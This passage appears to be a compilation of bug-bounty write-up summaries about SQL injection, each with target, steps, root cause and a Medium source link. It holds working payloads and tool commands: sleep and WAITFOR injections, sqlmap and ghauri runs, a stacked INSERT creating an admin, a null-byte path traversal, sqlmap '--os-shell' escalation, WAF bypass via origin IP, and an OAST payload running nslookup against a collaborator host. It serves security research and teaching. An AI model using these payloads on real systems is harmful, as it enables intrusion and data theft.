Root cause: The identifier in the DELETE handler is concatenated into SQL without parameterisation, so a time-based subquery executes even though the response returns no data.

> Source: https://medium.com/@jawadmahdi/blind-sql-injection-on-delete-request-486770af75a6

---

## Scam gambling site: admin panel blind SQLi with stacked INSERT, then path-traversal LFD

**Target:** Loot-box gambling site (scam operation)

**Severity/Bounty:** Not stated

1. `ffuf` the site and find an old admin panel at `/admin`; login payloads like `' or 1=1;--` fail.
2. Try time-based payloads instead: `' or sleep(10);--` makes the page hang - blind SQLi confirmed in the login field.
3. Run sqlmap to dump the schema; the `admins` table stores `password` (`$2y$10$` bcrypt) and `hash` (md5).
4. Use a stacked query to insert your own admin: `'; insert into admins (id,login,password,hash,date) VALUES (100001,'test','$2y$10$...','6e894...','');--` with a bcrypt hash generated locally, then log in.
5. The panel loads pages as `/admin?page=<name>` appending `.php`; `../index` is blocked, but the filter strips `../` only once, so `%2e%2e%2e%2f%2e%2findex` (= `..././index`) normalises to `../index` and works.
6. Add a null byte to defeat the extension: `?page=%2e%2e%2e%2f%2e%2findex.php%00` - arbitrary PHP files are included/read.
Root cause: The login query is injectable and the DB user permits stacked statements, while the page loader applies a non-recursive `../` filter and a fixed `.php` suffix that are both defeated by encoding and a null byte.

> Source: https://0x4kd.medium.com/stealing-from-scammers-using-sql-injection-ethical-hacking-payback-part-1-572cc7f6a12a

---

## SQL injection in a government CGI parameter found by grepping waybackurls output

**Target:** US government site - /cgi-bin/ws.exe/prod/cdbs/pubacc/prod/corrp_list.pl?Facility_id=

**Severity/Bounty:** Not stated (accepted, later marked duplicate)

1. Harvest historical URLs and their parameters: `waybackurls target.gov | grep "id="` (also `grep "="` for other parameter names).
2. Test each parameter with a single quote; the successful one was `?Facility_id=54570'`.
3. Do not expect the classic error text - the useful output was a database error mixed into the page: `Server = Heimdal ... MariaDB server version ... near '\'' at line 1`, which confirms the injection.
4. Attempt data extraction; the database was empty, so impact was limited to the injection itself.
5. Report the injectable parameter with the error output as proof (note: the same endpoint had been reported before).
Root cause: The legacy CGI handler concatenates the `Facility_id` parameter into a SQL query without parameterisation, exposing database error output.

> Source: https://medium.com/@ryuzakiryuga31/sql-injection-90c2a056c34

---

## SQL injection in a surveyId form field, extracted with sqlmap on the saved request

**Target:** Assessment portal (assessment.redacted.com) - /welcome/survey_result

**Severity/Bounty:** Rewarded (amount not stated)

1. Submit a survey and note the redirect to `/people-excellence/result-721.php`; changing 721 to 720 gives a server error - the number is a database-backed id.
2. Re-scan the target with a directory search to find the handler `/welcome/survey_result`.
3. Capture the multipart POST (fields: `surveyId`, `bcpTest1..9`, `company-name`, `username`, `email`); put two addresses in `email` and watch the response/redirect for anomalies.
4. Save the request to `sql_submit.txt` and run `sqlmap -r sql_submit.txt -p surveyId --level=5 --risk=3 --batch --dbs --time-sec=10`.
5. sqlmap confirms and enumerates the databases from the `surveyId` parameter; report with the extracted schema.
Root cause: The multipart `surveyId` field is concatenated into the SQL query behind the survey lookup, so a numeric id field is injectable.

> Source: https://tusharvaidya16.medium.com/a03-2021-injection-sql-injection-through-internal-directory-disclose-ecdef5230131

---

## Time-based blind SQL injection in a police portal escalated to OS command execution

**Target:** Indian police appreciation-letters portal

**Severity/Bounty:** Not stated (patched before publication)

1. The appreciation-letters search has `Subject`, `Date From` and `Date To` fields; intercept the request and start breaking the query with quotes.
2. Small content-length differences hint at injection but are inconclusive - confirm with a time delay instead: inject a sleep payload in `Subject` and watch the response time.
3. Increase the delay to 50 seconds; the response arrives about a minute later - time-based blind SQL injection in both the subject and date parameters.
4. Save the request and run sqlmap (`-r req.txt -p Subject`) to enumerate; extraction is slow, so stop once the DBMS is identified: Microsoft SQL Server.
5. Check privileges: the injection's current user is `dba`.
6. With DBA rights, run `sqlmap --os-shell`, then `whoami` - commands execute on the police server, turning the SQLi into RCE.
7. Report the injection plus the RCE proof (patched before disclosure).
Root cause: The search parameters are concatenated into an MSSQL query without parameterisation, and the injection runs as a DBA, which lets sqlmap's `--os-shell` execute operating-system commands.

> Source: https://medium.com/@Cybervenom/how-i-hacked-into-police-and-ivoted-attack-to-rce-83e5c7e5dfd6

---

## CVE-2022-38627: prepared-statement misuse in Linear eMerge E3 gave SQLite injection over the building controller

**Target:** Linear eMerge E3 Series (CVE-2022-38627) - /badging/badge_template_print.php

**Severity/Bounty:** Not stated (CVE, critical)

1. Source-review the PHP: `badge_template_print.php` takes an `idt` parameter and builds `$db->prepare(\"SELECT * FROM \".dbtable.\" where No = ?\")`.
2. Understand the prepared-statement lifecycle (parse, semantic check, bind, optimise, execute): the placeholder is only safe if the statement is fully fixed at prepare time.
3. Here the table/identifier is concatenated from user input *before* prepare, and the `idt` value is interpolated into the query string rather than bound - the placeholder is decorative.
4. Inject through `idt` (quote/boolean/time payloads) and confirm with a delay; the backend is SQLite, so use SQLite syntax and `sqlite_master` to enumerate schema.
5. Automate with sqlmap against the saved request; extract employee data and credentials.
6. With write access, insert a new employee record into the access-control database - the badge/controller grants that identity physical access to doors, cameras and elevators.
7. Report the injection and the physical-access impact; CVE-2022-38627 was assigned.
Root cause: The code concatenates identifiers into the SQL string and never binds the user value, so the 'prepared' statement is not parameterised and the endpoint is injectable, giving control over the building-access database.

> Source: https://omar0x01.medium.com/cve-2022-38627-a-journey-through-sqlite-injection-to-compromise-the-whole-enterprise-building-15cebd072ed6

---

## Airline site: SQL injection in news.php?id= extracted the admin table, XSS stole the session

**Target:** Airline website (redacted) - `news.php?id=`

**Severity/Bounty:** Not stated (rewarded)

1. Dork for dynamic parameters: `site:target.com inurl:id=` returns `https://www.target.com/news.php?id=2`.
2. Probe the parameter with a single quote and read the error behaviour (error page, incomplete page, DB error text, slow response).
3. An SQL error appeared, so confirm with sqlmap rather than hand-crafting: `sqlmap -u "https://www.target.com/news.php?id=2" --dbs`.
4. Enumerate the schema: `-D <db> --tables`, then `-D <db> -T tbladmin --columns` and dump the admin credentials.
5. Now raise the severity: run an XSS scanner over the same host (XStrike here) and verify each candidate manually.
6. On the reported page, put `xss` in the parameter and view source (CTRL+U) - the value lands inside a JavaScript block unquoted.
7. Replace it with the working XSS payload, confirm execution, and note that `HttpOnly` is absent on the session cookie, so `document.cookie` can be exfiltrated - combine SQLi + XSS in one report for impact.
Root cause: The `id` parameter is concatenated into a SQL query, and the same value is echoed unencoded into a JavaScript block, so the endpoint is both injectable and a cookie-theft XSS.

> Source: https://medium.com/@MR_NETWORK/xss-and-sql-injection-vulnerability-and-extraction-of-all-important-data-68f819affea2

---

## Blind SQL injection in a GraphQL query that sqlmap and Ghauri missed ($3,500)

**Target:** Private Bugcrowd program - multi-ccTLD retail site (GraphQL endpoint)

**Severity/Bounty:** USD 3500

1. The scope is `target.*` (ccTLDs only, no subdomains). Pull the Organization name from the main site's TLS certificate and search crt.sh + netlas.io for that organization to enumerate the ccTLDs.
2. Probe the resulting endpoints with httpx, then harvest parameters with ParamSpider (`--subs False --level high`) and `urldedupe`.
3. Filter the parameter dump: most URLs are identical product pages - drop them and keep the ~1,600 non-product URLs.
4. Run Nuclei over the curated list; one ccTLD site is flagged as using GraphQL.
5. Burp Scanner reports a possible SQLi when a single quote is sent in the request body (500 response). sqlmap and Ghauri both fail to confirm it.
6. Trust the scanner and work manually: capture the full GraphQL query. It takes a keyword (`M`/`F`/`NA`) and an integer, both as variables.
7. Inject a time-based MySQL payload into the keyword variable: `XOR(if(now()=sysdate(),sleep(9),0))XOR"Z` - the response is delayed by ~10 s, confirming blind SQLi.
8. Report the blind injection with the timing evidence; triaged and paid $3,500.
Root cause: A GraphQL variable is concatenated into the backend SQL query without parameterisation, so a time-based payload in the keyword argument executes in the database; the injection is invisible to sqlmap/Ghauri because it sits inside a JSON GraphQL document.

> Source: https://nav1n.medium.com/i-earned-3500-and-40-points-for-a-graphql-blind-sql-injection-vulnerability-5b7e428c477d

---

## A comment-out payload on the government medical portal's login form bypassed authentication entirely

**Target:** Government of India medical services portal (reported to CERT-IN)

**Severity/Bounty:** Critical (unauthenticated access to drug and employee data)

1. The classic `' OR 1=1--` login payload fails, so switch to a username that exists and cut the query short with a comment: `Admin'--`.
2. The resulting statement is `SELECT * FROM user WHERE username='admin'-- AND password='pass123';` - the password comparison is commented out, so any account whose username you know can be entered with any password.
3. Send it in the username field; the application accepts the login and opens the portal.
4. Behind the login the portal exposes sensitive material: drug and medicine records and employee details - fetch only what is needed for the proof, take no records.
5. Report to the CERT-In team (incident@cert-in.org.in) with the exact request/response pair; they acknowledged and fixed it.
6. Takeaway: the login query concatenates the username, so comment out the rest of the statement and try the obvious privileged usernames (admin, administrator, sysadmin) instead of the generic tautology.
Root cause: The login query concatenated the username directly into the SQL statement, so a trailing comment removed the password check and allowed authentication as any known username.

> Source: https://medium.com/@Cyber_siva/how-i-bypassed-the-admin-login-on-the-government-website-61b469cafd9d

---

## A blank subdomain hid a PHP page with `db` and `tbl` parameters that dumped the database

**Target:** UK government domain (bug bounty)

**Severity/Bounty:** Critical (full database access)

1. The main domain was an informative page, so the work went into the subdomains: a keyword-based wordlist with ffuf produced a host that answered 200 with a blank page - and nobody keeps an empty site, so it is worth a look.
2. Fuzz the paths of that host: an `/app` directory answered 403, and inside it `/path/app.php` existed.
3. Parameter fuzzing (a script that tries common parameter names) found two: `db` and `tbl`.
4. `subdomain.target.gov.uk/path/app.php?db=information_schema&tbl=schemata` listed the databases - the parameters are interpolated straight into the query.
5. From there it escalates mechanically: `db=<database>` enumerates the tables, `tbl=<table>` the columns, and the values follow - the whole database, including the application's own data.
6. Report with a schema listing and a couple of harmless rows; do not bulk-extract.
7. The habit: a blank 200 page is a lead, not a dead end, and a page under a generic name (`app.php`, `page.php`, `api.php`) is worth a parameter sweep.
Root cause: A PHP endpoint under a blank subdomain took the database and table names directly from the request and interpolated them into the query, giving unauthenticated access to the entire database.

> Source: https://ahmadmansourr.medium.com/hacking-the-uk-government-full-database-access-496a94e6cc9c

---

## Blind SQLi on an exposed login panel found via Shodan cert dork - ghauri extracts where sqlmap fails

**Target:** nomad.com scope / nomad.com.br panel (private BBP)

**Severity/Bounty:** N/A (out-of-scope dispute)

1. Find exposed infrastructure with the Shodan dork Ssl.cert.subject.CN:"nomad.com" - an 'index of /' listing shows cgi-bin and hnet directories.
2. hnet/ contains a login panel; test it for injection.
3. sqlmap on the request fails to extract databases/hostnames (--ignore-cod 401 --dbs --hostname); Burp Scanner flags the SQLi and Intruder shows timing delays between requests - blind SQLi confirmed.
4. Run ghauri -r request.txt --dbs --hostname instead - ghauri successfully extracts database names and hostnames (the company name appears in the DB names).
5. Note: the finding was on the .com.br TLD variant of the target and was triaged N/A as out of scope - scope boundaries of TLD variants matter.

Root cause: The login panel's parameters reach a SQL query unparameterized; blind/time-based injection confirmed by multiple tools, with ghauri succeeding where sqlmap's default heuristics fail.

> Source: https://medium.com/@nomad8061/sqli-with-extract-huge-data-just-got-n-a-5956c3b5297b

---

## Content-Type switch unlocks the injection - store_id arithmetic passes only as application/json

**Target:** e-commerce platform (store selector, Turkish write-up)

**Severity/Bounty:** -> (reported)

1. Locate the store-selector POST request: choosing a store in a city sends store_id (e.g. 2625) and returns that store's data in the response - a good UNION-based candidate.
2. Inject arithmetic first: store_id=2625-1 - the request returns NO data. Several more attempts fail; nearly give up.
3. KEY OBSERVATION: the platform was recently updated and the request's Content-Type changed from application/x-www-form-urlencoded to application/json - the OLD parser path and the NEW one treat the payload differently.
4. Switch the request back to the OTHER content type and resend 2625-1: the response now carries store 2624's data - the arithmetic was evaluated (SQLi confirmed through the alternate parser path).
5. With evaluation confirmed, build the UNION query: match the column count iteratively, then enumerate information_schema tables and columns directly in the response.
6. Technique: when an injection payload silently fails, replay it under EVERY content type the endpoint has ever accepted (urlencoded <-> JSON, and multipart) - parsers differ in what they pass through to the query.

Root cause: The two parser paths (urlencoded vs JSON) sanitize the store_id parameter differently, and the JSON path passes arithmetic expressions through to SQL unfiltered.

> Source: https://medium.com/@akostak/sql-i%CC%87njection-nedir-kar%C5%9F%C4%B1la%C5%9Ft%C4%B1%C4%9F%C4%B1m-vaka-708b17f5da9d

---

## Android app SQLi behind SSL pinning - EMP_ID in business_kpi goes boolean then time-based

**Target:** Android application API (undisclosed program)

**Severity/Bounty:** -> (database dump)

1. Login fails with 'Something Went Wrong' - SSL pinning; bypass with Frida (partial - an okhttp3 pinning layer remains un-bypassable).
2. Check Burp HTTP history anyway: the login request and sibling API calls were already captured BEFORE the pinning wall - work from those.
3. Spot the EMP_ID parameter on /api/business/business_kpi after logging in with random values.
4. Probe: append a single quote (') - 500 Internal Server Error (the query breaks).
5. Boolean differential: EMP_ID=3710+AND+1=0-- makes the data disappear while 1=1 keeps it - confirmed injection.
6. Escalate to time-based payloads (SLEEP/BENCHMARK variants) since the endpoint returns no error text - dump the database schema and contents through response-delay oracles.
7. Technique: mobile APIs behind SSL pinning still leak earlier-captured requests to Burp history; and 500-on-quote + boolean differential is the fastest injection confirmation on JSON-ish API params.

Root cause: The business_kpi endpoint concatenates the client-supplied EMP_ID into a SQL query without parameterization, and verbose 500s plus data-presence differentials expose the injection.

> Source: https://cyb3rmind.medium.com/2-bug-bounty-poc-time-based-sql-injection-to-dump-database-f8cfa089f393

---

## Dutch government pair - accesskey XSS under a '>'-blocking WAF, and blind SQLi in a hidden form field

**Target:** Dutch government VDP (1900+ scopes)

**Severity/Bounty:** -> (critical SQLi + XSS; swag x2)

1. XSS with the tag closed off: the URL reflects into a div but the WAF blocks '>' - no div escape, HTML/URL/double encoding all fail.
2. Execute INSIDE the input tag instead: payload ;default' accesskey='X' onclick='alert(document.domain)' (PortSwigger cheat sheet) - fires when the victim presses ALT+SHIFT+X (Windows) / CTRL+ALT+X (Mac), Firefox-only.
3. SQLi hunt discipline: gather all sites with LOGIN pages (static sites exhausted for XSS), try SQLi + blind XSS on every form.
4. Unhide hidden form fields in Burp settings - always test hidden fields.
5. The registration form's hidden channel_id parameter is OR boolean-blind injectable (TRUE submits, FALSE errors).
6. sqlmap fails (WAF): hand-roll a dump script instead - time-based payload if(now()=sysdate(),sleep(10),0) works, so script if((select <query>),sleep(10),0) lookups with manual delays to stay under the WAF's radar; extract information_schema tables/columns.
7. Technique: (1) accesskey payloads when '>' is filtered; (2) hidden form fields are a primary injection surface (channel_id-style params miss validation); (3) when sqlmap trips the WAF, a slow custom boolean/time script with sleeps usually walks right past it.

Root cause: The registration form's hidden channel_id parameter reaches a SQL query unvalidated, and the WAF blocks tag-closing characters but not attribute-injection or slow time-based SQL extraction.

> Source: https://medium.com/@neupanesindhu3/how-i-found-multiple-vulnerabilities-on-dutch-government-438059bcf88d

---

## Sorting parameters from JS files - quote ladder then ghauri where sqlmap gives up

**Target:** ex.service.example.com (private program, URL-set scope)

**Severity/Bounty:** four-figure euro bounty (PostgreSQL blind SQLi)

1. Scope was a set of URLs for different services with test credentials per role; browse as a normal user through Burp - the only interesting feature was a SORTING functionality.
2. Notice the intriguing parameters (here: selectedSources and SelectedTemplateNames) - names already seen while reading the site's JS files; JS-referenced params are the live attack surface.
3. Error-probe ladder on the param: single quote -> 500 Internal Server Error; doubled quote '' -> 200 OK; trailing backslash (must be %5c on Java/Tomcat apps) -> 400 Bad Request - the asymmetry confirms the input reaches a query parser unescaped.
4. Run sqlmap against the parameter (with session cookie): it identifies the DBMS as PostgreSQL but retrieves NOTHING.
5. Do not stop at a sqlmap negative - switch tools: ghauri -u '<url>?selectedSources=someSources' --dbms=postgres --cookie='JSESSIONID=...' --dbs
6. Ghauri confirms the injection: boolean-based blind (') OR 06690=6690 OR ('04586'='4586) and time-based blind (') AND 4564=(SELECT 4564 FROM PG_SLEEP(6)) OR ('04586'='4586) - and enumerates the databases.
7. Report; triaged and forwarded within an hour, bounty the next day.
8. Technique: (1) when sqlmap detects the DBMS but fails to extract, ghauri is the strongest second opinion (different parsing/engine heuristics); (2) the quote/double-quote/backslash ladder is a fast manual confirmation before any tool run; (3) sorting/filter parameters surfaced in JS files are prime SQLi candidates - developers rarely parameterize ORDER BY/filter lists.

Root cause: The sorting/filter parameters (selectedSources, SelectedTemplateNames) were concatenated unescaped into a PostgreSQL query, allowing boolean- and time-based blind SQL injection.

> Source: https://machiavellli.medium.com/how-i-got-my-first-bounty-65ad8a1763de

---

## OAST-based SQLi payloads - async queries make time-based blind fail silently

**Target:** multiple bug bounty targets

**Severity/Bounty:** $20,000 total in one month (multiple programs)

1. Problem: a target IS vulnerable to SQL injection, but the classic time-based payload XOR(if(now()=sysdate(),sleep(5),0))XOR detects nothing - the response always returns promptly.
2. Root cause (from PortSwigger's blind SQLi material): the application executes the injected query ASYNCHRONOUSLY - it continues processing the user's request in the original thread and runs the SQL query (e.g. saving a tracking/analytics parameter) in another thread; time-based and error-based signals never reach the response.
3. Detector: out-of-band (OAST) payloads that trigger an external DNS/HTTP interaction regardless of response timing - PostgreSQL: copy (SELECT '') to program 'nslookup BURP-COLLABORATOR-SUBDOMAIN' (cheat sheet: portswigger.net/web-security/sql-injection/cheat-sheet; OAST payload classes exist per DBMS).
4. Confirmation: any DNS interaction on the collaborator/interactsh domain proves the injected value reached and was executed by the database - even though the HTTP response looks completely clean.
5. Hunting reality check: almost no hunter wordlists include OAST SQLi payloads (they solved a PortSwigger lab that NO time-based payload could) - so targets whose queries run async stay vulnerable indefinitely; the author made $20k in a month on targets other hunters had already passed over.
6. Technique: (1) when a parameter smells injectable (goes to analytics/tracking/async storage) but time-based blind fails, switch to OAST payloads BEFORE concluding it is clean; (2) the async-query pattern is documented application behavior (analytics cookies, logging pipelines) - treat 'clean response' as 'no signal', never as 'no injection'; (3) per-DBMS OAST payload set is a permanent part of the kit.

Root cause: The application executed the injected SQL query asynchronously in a background thread (analytics/tracking storage), so no response-based signal (timing, errors) could ever reveal the injection - only out-of-band DNS interaction proves it.

> Source: https://medium.com/@pranshux0x/super-blind-sql-injection-20000-bounty-thousands-of-targets-still-vulnerable-f9b013765448

---

## WAF blocking the SQLi - go around it via the origin IP

**Target:** redacted.com subdomain hosting a third-party analytics service (HackerOne program)

**Severity/Bounty:** 500 EUR

1. Recon: subfinder -> httpx with the -td and -ip flags (appends the technology and the IP per subdomain); sub.redacted.com shows PHP + MySQL and its IP address.
2. The admin login is a POST with a login_name parameter; appending a single quote returns a 500 - a strong injection pointer (the value reaches the database unsafely).
3. Basic MySQL payloads are blocked by the WAF sitting in front of the domain.
4. Bypass by path, not by payload: the httpx-discovered IP is the ORIGIN - send the same request directly to that IP (verified via Shodan) and the WAF is absent entirely.
5. With the WAF out of the path, fire a time-based blind payload: 'XOR(if(now()=sysdate(),(sleep((((10)))),0))XOR'X - the nested brackets are WAF-evasion padding (later found unnecessary on the origin path).
6. The 10-second server delay confirms the injection; hand the request to Ghauri to enumerate database names; report with a video PoC. Rewarded 500 EUR.
7. Technique: (1) always capture the IP per subdomain during recon (httpx -ip) - when a WAF fronts the domain, the same request sent directly to the origin IP (with the Host header) often skips the WAF entirely; (2) a 500 on a single quote in a login parameter is a first-class injection signal - the exception path proves the value is interpolated; (3) bracket-nesting inside sleep() is a cheap WAF-evasion shape for time-based payloads when the origin path is not available; (4) once the delay oracle is proven, Ghauri (or sqlmap) automates the blind enumeration.

Root cause: The analytics service's login parameter was interpolated unsafely into a MySQL query (blind SQL injection), and the WAF protecting the domain could be bypassed entirely by sending requests directly to the origin IP discovered during recon.

> Source: https://medium.com/@adebayosec/my-first-bounty-a-story-of-a-blind-sql-injection-69d9ad6716b6

---

## ORDER BY and filter-parameter SQLi - order[column] and date-range keys, then the konfigsmtp table for mail-server credentials

**Target:** campus e-learning SIAKAD app (third-party vendor, multi-tenant - 301 client databases)

**Severity/Bounty:** full multi-tenant database read plus validated SMTP access (rewarded, amount undisclosed)

1. Log in with student credentials (NIM/NIK) and walk the app's features in Burp capturing every request; two /v1/ API endpoints stood out.
2. Probe every parameter with a single quote ('): on GET /v1/pengumuman the order[tanggalPublish] parameter returned a MySQL error - injection in the ORDER BY column-name position. On GET /v1/mahasiswa/{id}/mutasi_ccash/semua the date-range keys tanggal[mulai] and tanggal[hingga] errored the same way.
3. Feed the raw request file to sqlmap (-r req.txt): the order-parameter injection dumped 301 databases - the vendor is multi-tenant and one campus's app exposed EVERY client campus's data (admins and students: NIK, full names, addresses, parents, schools).
4. On the second endpoint sqlmap enumerated the campus's own 3 databases (-D <db> --tables); the table konfigsmtp stood out - tables named konfig/smtp/mail/settings usually hold mail-server credentials.
5. --columns then -C <cols> --dump on konfigsmtp yielded the SMTP host/user/password the app uses to send email.
6. Validate credentials by USE, not assumption: a small PHP script (or swaks) sends a test mail through the internal SMTP server to your own address - the delivery confirmation plus the message in the inbox proves the credentials work and the mail server trusts them.
7. Technique: (1) ORDER BY / sort column parameters (order[col], sort, orderBy) are a distinct injection surface - values land in the column-name position where quoting rules differ; probe them with a single quote exactly like filter values and hand the raw request to sqlmap; (2) array-style filter params (order[tanggalPublish], tanggal[mulai]) are part of the same surface - test each key individually; (3) once database read is achieved, enumerate tables for config/credential stores (konfigsmtp, settings, config, mail) - SMTP credentials turn a data-theft bug into mail-server access (phishing as the organization); (4) validate mail credentials by sending yourself a test mail - a delivered message is the impact proof; (5) on vendor/multi-tenant apps, one client's SQLi reaching the shared database server means every client's data - enumerate the databases to size the real impact.

Root cause: The API passed the order[tanggalPublish] column selector and the tanggal[mulai]/tanggal[hingga] date-filter values into MySQL queries without sanitization, and the shared database server held every client campus's data plus a konfigsmtp table with plaintext SMTP credentials.

> Source: https://rdnzx.medium.com/mendapatkan-akses-smtp-melalui-celah-sql-injection-f6d593fcad5e

---

## Second-order SQLi via the post-login detail query - payload-username registration, error oracle on the account page, VARCHAR truncation measurement, and first-row hijack

**Target:** Conquer Online private server ranked #1 on XtremeTop100 (XAMPP 8.0.13 / Windows / PHP; GM email and transaction history exposed)

**Severity/Bounty:** low-to-medium impact (owner-account data reached, no full dump)

1. Recon first: the exposed XAMPP default /dashboard and a working /phpinfo page leak the stack (XAMPP 8.0.13, Windows, PHP version, loaded extensions, file paths) before any payload is sent.
2. Test the login directly - nothing (prepared statements + escaping in the authentication query). The first query is safe; hunt for the SECOND one.
3. Reason about the post-login flow: right after authentication the /account page shows email, orders, state, lastSeen - data the server must fetch with a SECOND query keyed on the USERNAME you typed. If that second query interpolates the raw string, the registration form is a storage point for second-order SQLi.
4. Detection oracle: register a new account whose USERNAME is a payload (wezz' order by 10000;#--) - bypass the front-end JavaScript character filter by sending the registration through Burp - then log in: an SQL error / blank white page on /account proves the second query interpolates the stored username raw.
5. First-row hijack: register the username dsadsa' or '1=1 - at login the detail query returns the FIRST row of the accounts table: the game OWNER's account data (email, transaction history).
6. Measure the storage limit for UNION work: craft a UNION SELECT with 14 columns as the username - login fails; the username column is VARCHAR(~21), so long payloads are TRUNCATED into invalid SQL. Find the exact limit by registering progressively shorter payloads (login starts succeeding again at <=21 chars) - the truncation point IS the column size.
7. Exploit within the constraint: with only ~21 characters a full UNION is impractical, but the OR-based row manipulation still yields the owner/GM email and transaction history - report the second-order injection with the demonstrated data reach.
8. Technique: (1) whenever a page renders RICH account data right after login, model the SECOND query - it re-uses the identifier you typed at the login form, and that identifier was stored at REGISTRATION time: the registration form is the injection point, the post-login page is the sink; (2) the register-payload-then-login error oracle cleanly distinguishes interpolated second queries from prepared ones; (3) front-end character filters (backtick/quote stripping in JS) mean nothing - the registration request replayed through Burp stores the raw payload; (4) VARCHAR column limits truncate stored payloads - measure the exact limit with incremental truncation (the length at which login starts succeeding again), then design payloads to fit; (5) when UNION does not fit, an OR '1=1' fragment in the stored identifier hijacks the query's row selection (first row = owner/bootstrap account).

Root cause: The authentication query used prepared statements, but the post-login detail query interpolated the stored username string directly, so a payload registered as a username executed at every subsequent login - with the VARCHAR(~21) username column as the only effective payload-size constraint.

> Source: https://medium.com/@alkaptonurea/how-i-found-a-secondary-sql-injection-in-a-top-3-gaming-platform-abdd4eb461a7

---

## Non-standard framework-unrelated cookies are custom code - battery them for SQLi on EVERY page, not just where they are set

**Target:** proprietary industrial maintenance system (Engeman, SQL Server backend); published as CVE-2025-8220 via VulDB after client-mediated disclosure

**Severity/Bounty:** high; all tables enumerated (config, integrations, users, PII of business contacts); stacked queries allowed arbitrary record modification

1. Notice the odd cookie at first page load: a cookie NOT belonging to the framework in use (here 'LanguageCombobox', holding the UI language selection) is a hand-rolled code path, not framework plumbing - flag every such non-standard cookie as a first-class injection candidate.
2. Battery the cookie on every page, not just the page that sets it: the same cookie value was inert on the root and login pages but injectable on the PASSWORD-RECOVERY page (a GET with the malicious cookie value). Cookie inputs are page-dependent: re-send the poisoned cookie against every reachable endpoint before declaring it clean.
3. Confirm error-based first: a single quote in the cookie propagated a raw DB error ("Unclosed quotation mark after the character string...Incorrect syntax near") on the recovery page; adding a second quote to close the string made the page load normally - proof the value lands inside a SQL string.
4. Fingerprint the DB by blind delay: payload ' WAITFOR DELAY '0:0:10' produced a TWENTY-second response (exactly double the requested delay) - the payload was evaluated twice, and the doubling itself is a SQL Server signature (WAITFOR syntax).
5. Run sqlmap on the cookie parameter (--cookie or -p with the cookie in the request file) to enumerate databases/tables/columns.
6. Write a tamper script when object-reference formats conflict: sqlmap's default <database>.dbo.<table> references caused HTTP 500s in this app; a small custom tamper adjusting the payload's object-reference format fixed extraction (author published theirs).
7. Escalate to integrity impact with stacked queries (SQL Server): UPDATE a single-record config column (e.g. the JWTVALIDTOKEN flag in CFGGERAL) to demonstrate arbitrary record modification - read-only extraction plus a demonstrated write is the difference between information disclosure and integrity/availability impact.
8. Technique: (1) framework-unrelated cookies = custom SQL, and custom SQL is where concatenation lives; (2) language/theme/currency preference cookies are the classic carriers of this bug class - they feed conditional rendering lookups nobody parameterizes; (3) closed-door apps (login + password recovery only) still expose the recovery page as an unauthenticated injection surface - it is often the ONLY unauthenticated DB-touching endpoint; (4) when a pentest looks cold, the password-recovery and first-load cookie surfaces are the retry lane; (5) CVE lane: vendor-proprietary software flaws disclosed through the client can be published via VulDB for a CVE identifier when the vendor has no direct channel.

Root cause: The application concatenated the raw LanguageCombobox cookie value into a SQL query on the password-recovery page without parameterization, so any visitor could inject SQL through a cookie set at first page load.

> Source: https://m3m0o.medium.com/from-a-boring-engagement-to-uncovering-a-high-severity-cve-6ed52b5f618f
